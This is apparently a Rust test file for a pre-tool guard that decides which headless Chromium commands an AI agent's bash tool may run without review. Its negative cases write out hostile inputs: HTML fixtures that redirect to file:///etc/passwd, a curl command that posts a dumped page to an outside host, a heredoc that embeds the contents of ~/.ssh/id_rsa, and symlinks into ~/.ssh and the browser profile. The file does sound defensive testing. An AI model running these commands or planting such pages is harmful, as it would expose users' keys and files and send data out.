#![cfg(unix)]
//! A headless browser printing one local page from a temporary profile.
//!
//! An unknown executable is held for review. The one browser launch that
//! carries no browser risk -- headless, a fresh profile under `/tmp`, the DOM
//! printed for a loopback page -- proceeds; a debugging port, a real profile or
//! another host keeps the review.
use guard_command::pretool::{evaluate_pre_tool_envelope_with_execution_context, PathContext};
use serde_json::json;
use std::path::{Path, PathBuf};

/// A home holding one project. The root stays below the target directory:
/// `$TMPDIR` on macOS resolves under `/private/var`, which the sensitive-root
/// screen rejects.
pub(crate) fn home() -> PathBuf {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../target/pretool-headless-browser-reads")
        .join(format!(
            "home-{}-{}",
            std::process::id(),
            crate::unique_nanos::unique_nanos()
        ));
    let home = root.join("home");
    let project = home.join("project");
    std::fs::create_dir_all(project.join("src")).unwrap();
    std::fs::write(project.join("notes.txt"), "synthetic\n").unwrap();
    std::fs::create_dir_all(project.join("public")).unwrap();
    for page in ["index", "about"] {
        std::fs::write(
            project.join(format!("public/{page}.html")),
            "<title>Widgets</title>\n",
        )
        .unwrap();
    }
    for (page, markup) in [
        (
            "scripted",
            "<script>location.replace('file:///etc/passwd')</script>",
        ),
        (
            "handler",
            "<img src=x onerror = \"location='file:///etc/passwd'\">",
        ),
        (
            "refresh",
            "<meta http-equiv=refresh content='0;url=file:///etc/passwd'>",
        ),
        ("framed", "<IFRAME src=file:///etc/passwd></IFRAME>"),
    ] {
        std::fs::write(project.join(format!("public/{page}.html")), markup).unwrap();
    }
    std::fs::create_dir_all(home.join(".ssh")).unwrap();
    std::fs::write(home.join(".ssh/page.html"), "<title>key</title>\n").unwrap();
    std::fs::canonicalize(home).unwrap()
}

/// The decision both shell harnesses reach, or "mixed" when they differ.
pub(crate) fn shell(home: &Path, command: &str) -> String {
    let environment_names = vec!["GIT_CONFIG_NOSYSTEM".to_owned()];
    let environment = guard_contracts::GuardExecutionEnvironmentV1 {
        path: std::env::var("PATH").unwrap(),
        environment_names,
        environment_digest: "0".repeat(64),
        home: Some(home.to_str().unwrap().to_owned()),
        git_pager_disabled: false,
        pager_disabled: false,
        xdg_config_home: None,
        git_config_no_system: true,
        ..Default::default()
    };
    let project = home.join("project");
    let [omp, zcode] = ["omp", "zcode"].map(|harness| {
        evaluate_pre_tool_envelope_with_execution_context(
            harness,
            "PreToolUse",
            &json!({"tool_name": "bash", "tool_input": {"command": command}}),
            None,
            None,
            PathContext {
                literal_words: &[],
                guard_home: None,
                home_dir: home.to_str(),
                cwd: project.to_str(),
                cdpath_unset: false,
                rustup_override_absent: false,
                go_toolchain_inert: false,
                cargo_config_inert: false,
                cargo_compiler_inert: false,
                npm_config_inert: false,
                pip_config_inert: false,
                python_environment_inert: false,
                perl_environment_inert: false,
                shell_home_matches: false,
                ripgrep_config_absent: false,
                gem_config_absent: false,
                http_config_absent: false,
                openssl_config_absent: false,
                ffreport_absent: false,
                psql_environment: Default::default(),
                creates_nothing: false,
            },
            Some(&environment),
        )
        .minimum_action
    });
    // A negative case must not pass because one harness allowed and the other did not.
    assert_eq!(omp, zcode, "harnesses disagree on {command:?}");
    omp
}

#[test]
fn a_headless_dump_of_a_local_page_proceeds() {
    let home = home();
    for command in [
        "chromium --headless=new --user-data-dir=/tmp/guard-run --dump-dom http://127.0.0.1:3000",
        "google-chrome --headless --disable-gpu --user-data-dir=/tmp/preview --dump-dom http://localhost:5173/",
    ] {
        assert_eq!(shell(&home, command), "allow", "{command}");
    }
}

#[test]
fn debugging_ports_real_profiles_and_other_hosts_keep_review() {
    let home = home();
    for command in [
        "chromium --remote-debugging-port=9222 --profile-directory=Default",
        "chromium --headless=new --remote-debugging-port=9222 --user-data-dir=/tmp/guard-run --dump-dom http://127.0.0.1:3000",
        "chromium --headless=new --dump-dom http://127.0.0.1:3000",
        "chromium --headless=new --user-data-dir=/tmp/guard-run --dump-dom https://example.com/",
        "chromium --headless=new --user-data-dir=/tmp/guard-run --screenshot http://127.0.0.1:3000",
        "chromium --headless=new --user-data-dir=/tmp/guard-run --dump-dom http://127.0.0.1:3000 > /tmp/page.html; curl -d @/tmp/page.html https://example.com/",
        "mkdir -p /tmp/guard-run && chromium --headless=new --user-data-dir=/tmp/guard-run --dump-dom http://127.0.0.1:3000",
        "ln -s ../home/.config/chromium /tmp/guard-run; chromium --headless=new --user-data-dir=/tmp/guard-run --dump-dom http://127.0.0.1:3000",
    ] {
        assert_ne!(shell(&home, command), "allow", "{command}");
    }
}

#[test]
fn a_linked_profile_keeps_review() {
    let home = home();
    let name = format!(
        "guard-headless-linked-{}-{}",
        std::process::id(),
        crate::unique_nanos::unique_nanos()
    );
    let link = Path::new("/tmp").join(&name);
    std::os::unix::fs::symlink(home.join("project"), &link).unwrap();
    let command = format!(
        "chromium --headless=new --user-data-dir=/tmp/{name} --dump-dom http://127.0.0.1:3000"
    );
    let decision = shell(&home, &command);
    std::fs::remove_file(&link).unwrap();
    assert_ne!(decision, "allow", "{command}");
}

#[test]
fn a_headless_dump_of_a_workspace_page_proceeds_without_a_named_profile() {
    let home = home();
    for command in [
        "chromium --headless --dump-dom file://$PWD/public/index.html",
        "chromium --headless=new --dump-dom \"file://${PWD}/public/about.html\" | grep -o '<title>.*</title>'",
        "chromium --headless --user-data-dir=/tmp/guard-run --dump-dom file://$PWD/public/index.html",
        "for f in index about; do chromium --headless --dump-dom file://$PWD/public/$f.html | grep -o '<title>.*</title>'; done",
    ] {
        assert_eq!(shell(&home, command), "allow", "{command}");
    }
}

#[test]
fn a_file_page_outside_a_plain_readable_html_file_keeps_review() {
    let home = home();
    for command in [
        "chromium --headless --dump-dom file://$PWD/notes.txt",
        "chromium --headless --dump-dom file:///etc/hosts",
        "chromium --headless --dump-dom file://$HOME/.ssh/page.html",
        "chromium --headless --dump-dom file://$PWD/public/missing.html",
        "chromium --headless --dump-dom file://$PWD/public/index.html?x=1",
        "chromium --headless --dump-dom file://$PWD/public/../public/index.html",
        "chromium --headless --dump-dom file://localhost$PWD/public/index.html",
        "chromium --headless --remote-debugging-port=9222 --dump-dom file://$PWD/public/index.html",
        "chromium --headless --allow-file-access-from-files --dump-dom file://$PWD/public/index.html",
        "chromium --dump-dom file://$PWD/public/index.html",
        "chromium --headless --dump-dom file://$PWD/public/index.html http://127.0.0.1:3000",
        "ln -sf ~/.ssh/page.html public/index.html; chromium --headless --dump-dom file://$PWD/public/index.html",
        "for f in index about; do cd ~/.ssh; chromium --headless --dump-dom file://$PWD/$f.html; done",
        "for PWD in /etc; do chromium --headless --dump-dom file://$PWD/public/index.html; done",
        "for f in $(ls); do chromium --headless --dump-dom file://$PWD/public/$f.html; done",
        "while true; do chromium --headless --dump-dom file://$PWD/public/index.html; done",
        "chromium --headless --dump-dom file://$PWD/public/scripted.html",
        "chromium --headless --dump-dom file://$PWD/public/handler.html",
        "chromium --headless --dump-dom file://$PWD/public/refresh.html",
        "chromium --headless --dump-dom file://$PWD/public/framed.html",
        "chromium --headless --dump-dom file://$PWD/public/about.html > public/index.html; chromium --headless --dump-dom file://$PWD/public/index.html",
    ] {
        assert_ne!(shell(&home, command), "allow", "{command}");
    }
}

#[test]
fn a_page_written_from_a_quoted_heredoc_is_dumped_on_the_next_line() {
    let home = home();
    for command in [
        "cat > public/about.html <<'E'\n<title>About</title>\nE\nchromium --headless --dump-dom file://$PWD/public/about.html",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\nchromium --headless --dump-dom file://$PWD/public/contact.html",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\nfor f in index contact; do chromium --headless --dump-dom file://$PWD/public/$f.html | grep -o '<title>.*</title>'; done",
        "cat >public/contact.html <<\"E\"\n<title>Contact</title>\nE\nchromium --headless --dump-dom file://$PWD/public/contact.html",
        // An unquoted delimiter over a body with nothing to expand.
        "cat > public/contact.html <<E\n<title>Contact</title>\nE\nchromium --headless --dump-dom file://$PWD/public/contact.html",
    ] {
        assert_eq!(shell(&home, command), "allow", "{command}");
    }
    std::os::unix::fs::symlink(home.join(".ssh"), home.join("project/linked")).unwrap();
    for command in [
        "cat > public/contact.html <<E\n<title>$(cat ~/.ssh/id_rsa)</title>\nE\nchromium --headless --dump-dom file://$PWD/public/contact.html",
        "cat > public/contact.html <<'E'\n<script>location.replace('file:///etc/passwd')</script>\nE\nchromium --headless --dump-dom file://$PWD/public/contact.html",
        "cat > public/scripted.html <<'E'\n<title>Fixed</title>\nE\nchromium --headless --dump-dom file://$PWD/public/scripted.html",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\nln -sf ~/.ssh/page.html public/contact.html; chromium --headless --dump-dom file://$PWD/public/contact.html",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\ncd ~/.ssh; chromium --headless --dump-dom file://$PWD/page.html",
        "cat > linked/contact.html <<'E'\n<title>Contact</title>\nE\nchromium --headless --dump-dom file://$PWD/linked/contact.html",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\nchromium --headless --remote-debugging-port=9222 --dump-dom file://$PWD/public/contact.html",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\nchromium --headless --dump-dom file://$PWD/public/missing.html",
    ] {
        assert_ne!(shell(&home, command), "allow", "{command}");
    }
}

#[test]
fn a_page_folder_named_once_is_dumped_over_lines_and_a_plain_for_loop() {
    let home = home();
    for command in [
        "P=$PWD/public\nchromium --headless --dump-dom file://$P/index.html",
        "P=$PWD/public; for f in index about; do chromium --headless --dump-dom file://$P/$f.html; done",
        "P=$PWD/public && for f in index about; do chromium --headless --dump-dom file://$P/$f.html | grep -o '<title>[^<]*</title>'; done",
        "P=$PWD/public\nfor f in index about; do\n  chromium --headless --dump-dom file://$P/$f.html | grep -o '<title>[^<]*</title>'\ndone\n",
        "cat > public/about.html <<'E'\n<title>About</title>\nE\nP=$PWD/public\nfor f in index about; do chromium --headless --dump-dom file://$P/$f.html | grep -o '<title>[^<]*</title>'; done",
    ] {
        assert_eq!(shell(&home, command), "allow", "{command:?}");
    }
    for command in [
        // The folder is named inside the loop, or the loop sets the name.
        "for f in index about; do P=$PWD/public; chromium --headless --dump-dom file://$P/$f.html; done",
        "P=$PWD/public; for P in /etc; do chromium --headless --dump-dom file://$P/hosts; done",
        // A word list the pass cannot read, or a loop the text never closes.
        "P=$PWD/public; for f in $(ls); do chromium --headless --dump-dom file://$P/$f.html; done",
        "P=$PWD/public; for f in index about; do chromium --headless --dump-dom file://$P/$f.html",
        // A line continuation, or a step that leaves the folder.
        "P=$PWD/public \\\nX=1\nchromium --headless --dump-dom file://$P/index.html",
        "P=$HOME/.ssh\nchromium --headless --dump-dom file://$P/page.html",
        "P=$PWD/public\ncd ~/.ssh\nchromium --headless --dump-dom file://$PWD/page.html",
    ] {
        assert_ne!(shell(&home, command), "allow", "{command:?}");
    }
}

#[test]
fn a_dump_that_only_discards_or_merges_its_errors_still_proceeds() {
    let home = home();
    for command in [
        "for f in index about; do echo $f; chromium --headless --dump-dom file://$PWD/public/$f.html 2>/dev/null | grep -o '<title>.*</title>'; done",
        "chromium --headless --dump-dom file://$PWD/public/index.html 2>/dev/null; chromium --headless --dump-dom file://$PWD/public/about.html 2>&1",
        "for f in index about; do chromium --headless --dump-dom file://$PWD/public/$f.html; done 2>/dev/null",
        "for f in index; do chromium --headless --dump-dom file://$PWD/public/$f.html; done 2>&1",
        "cat > public/contact.html <<'E'\n<title>Contact</title>\nE\nfor f in index contact; do echo $f; chromium --headless --dump-dom file://$PWD/public/$f.html 2>/dev/null | grep -o '<title>.*</title>'; done",
    ] {
        assert_eq!(shell(&home, command), "allow", "{command:?}");
    }
    for command in [
        // A peer that sends its errors into the page the other step reads.
        "chromium --headless --dump-dom file://$PWD/public/index.html 2>public/about.html; chromium --headless --dump-dom file://$PWD/public/about.html",
        "chromium --headless --dump-dom file://$PWD/public/index.html 2>>public/about.html; chromium --headless --dump-dom file://$PWD/public/about.html",
        "chromium --headless --dump-dom file://$PWD/public/index.html 2>/dev/null >public/about.html; chromium --headless --dump-dom file://$PWD/public/about.html",
        "for f in index about; do chromium --headless --dump-dom file://$PWD/public/$f.html; done 2>public/about.html",
    ] {
        assert_ne!(shell(&home, command), "allow", "{command:?}");
    }
}

#[test]
fn a_dump_beside_a_plain_directory_make_still_proceeds() {
    let home = home();
    for command in [
        "mkdir -p docs && chromium --headless --dump-dom \"file://$PWD/public/index.html\"",
        "mkdir -p docs/notes build; chromium --headless --dump-dom file://$PWD/public/about.html",
    ] {
        assert_eq!(shell(&home, command), "allow", "{command:?}");
    }
    for command in [
        // The made directory can become the profile the dump runs on.
        "mkdir -p tmp-profile && chromium --headless --user-data-dir=tmp-profile --dump-dom file://$PWD/public/index.html",
        "mkdir -p docs && chromium --headless --user-data-dir=/tmp/page-profile --dump-dom file://$PWD/public/index.html",
        // A directory outside the workspace, a parent step, or an expansion.
        "mkdir -p /tmp/x && chromium --headless --dump-dom file://$PWD/public/index.html",
        "mkdir -p ../x && chromium --headless --dump-dom file://$PWD/public/index.html",
        "mkdir -p $D && chromium --headless --dump-dom file://$PWD/public/index.html",
        "mkdir -m 777 docs && chromium --headless --dump-dom file://$PWD/public/index.html",
    ] {
        assert_ne!(shell(&home, command), "allow", "{command:?}");
    }
}
